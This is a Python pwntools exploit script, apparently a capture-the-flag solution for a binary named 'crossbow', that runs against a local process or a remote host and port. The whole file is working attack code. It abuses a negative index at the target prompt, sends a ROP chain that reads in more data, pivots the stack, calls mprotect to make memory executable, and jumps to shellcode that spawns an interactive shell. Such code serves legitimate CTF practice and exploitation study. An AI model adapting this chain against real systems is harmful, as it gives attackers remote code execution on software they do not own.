from pwn import *
import sys
#Cre: vilex1337

# python3 solve.py                 local binary
# python3 solve.py <host> <port>   remote

_path = "./crossbow"
exe = context.binary = ELF(_path, checksec=False)

def conn():
    if len(sys.argv) == 3:
        return remote(sys.argv[1], int(sys.argv[2]))
    return process(_path)

def p(_data, _arch = 64, endian = 'little'):
    switcher = {
        64: p64(_data & 0xffffffffffffffff, endian),
        32: p32(_data & 0xffffffff, endian),
        16: p16(_data & 0xffff, endian),
        8:  p8(_data & 0xff, endian)
    }
    return switcher[_arch]

chall = conn()

def _sendline(_rgx, _data):
    chall.sendlineafter(_rgx, _data)

def check():
    chall.interactive()
    exit()

def main():
    _sendline(b'Select target to shoot: ', b'-2')
    _mprotect = 0x40A324
    _shellcode = 0x40f800
    _syscall = 0x40A34C
    _pop_rax = 0x401001
    _pop_rdi = 0x401d6c
    _pop_rsi = 0x40566b
    _pop_rdx = 0x401139
    _jmp_rax = 0x40109f
    _pop_rsp = 0x4018b5
    payload = p(0) + p(_pop_rax) + p(0) + p(_pop_rdi) + p(0) + p(_pop_rsi) + p(_shellcode) + p(_pop_rdx) + p(0x300) + p(_syscall)
    payload += p(0) + p(_pop_rsp) + p(_shellcode)
    print(len(payload))
    _sendline(b'> ', payload)
    payload = p(_pop_rdi) + p(_shellcode + 0x100) + p(_pop_rsi) + p(0x100) + p(_pop_rdx) + p(7) + p(_mprotect) + p(_pop_rax) + p(_shellcode + 0x100) + p(_jmp_rax)
    payload += b'\x00' * (0x100 - len(payload)) + asm(shellcraft.sh())
    sleep(1)
    chall.sendline(payload)
    check()

if __name__ == "__main__":
    main()
